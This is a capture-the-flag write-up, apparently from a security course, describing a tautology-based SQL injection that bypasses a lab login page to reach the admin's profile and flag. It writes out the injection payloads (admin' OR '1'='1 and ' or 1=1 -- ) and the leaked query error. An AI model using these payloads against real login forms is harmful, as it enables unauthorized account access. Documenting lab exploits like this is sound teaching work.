# Challenge `I will take care of this site` writeup

- **Vulnerability**: What type of vulnerability is being exploited
    SQL Injection (Tautology-based authentication bypass)
- **Where**: Where is the vulnerability present
    Login page, specifically on the username parameter
- **Impact**: What results of exploiting this vulnerability
    Allows unauthorized authentication as any user (specifically admin) without credentials
- **NOTE**: Any other observation
    The application uses SQLite database and exposes detailed error messages which helped a lot crafting the injection
    In the username field, enter the payload: `admin'` It revealed this error:
    ```
    (sqlite3.OperationalError) near "ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb": syntax error [SQL: SELECT id, username, password, bio, age, jackpot_val FROM user WHERE username = 'admin'' AND password = 'ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb'] (Background on this error at: https://sqlalche.me/e/14/e3q8)
    ```

## Steps to reproduce

1. Navigate to the login page at `/login`
2. In the username field, enter the payload: `admin' OR '1'='1`
    The application processes the SQL query in the following way:
    ```sql
    SELECT id, username, password, bio, age, jackpot_val
    FROM user
    WHERE username = 'admin' OR '1'='1' AND password = '[hash]'
    ```
    Due to SQL operator precedence (AND before OR), this evaluates as:
    ```sql
    WHERE (username = 'admin') OR ('1'='1' AND password = '[hash]')
    ```

    PS.: another solution could comment out the rest of the code, with the payload `' or 1=1 -- `
3. Enter any value in the password field
4. Submit the login form
5. Authentication succeeds, granting access as the admin user
6. Navigate to the admin profile page `Profile (admin)`
7. The flag `SSof{...}` will be displayed in the bio section of the profile and we will have total access to everything of admin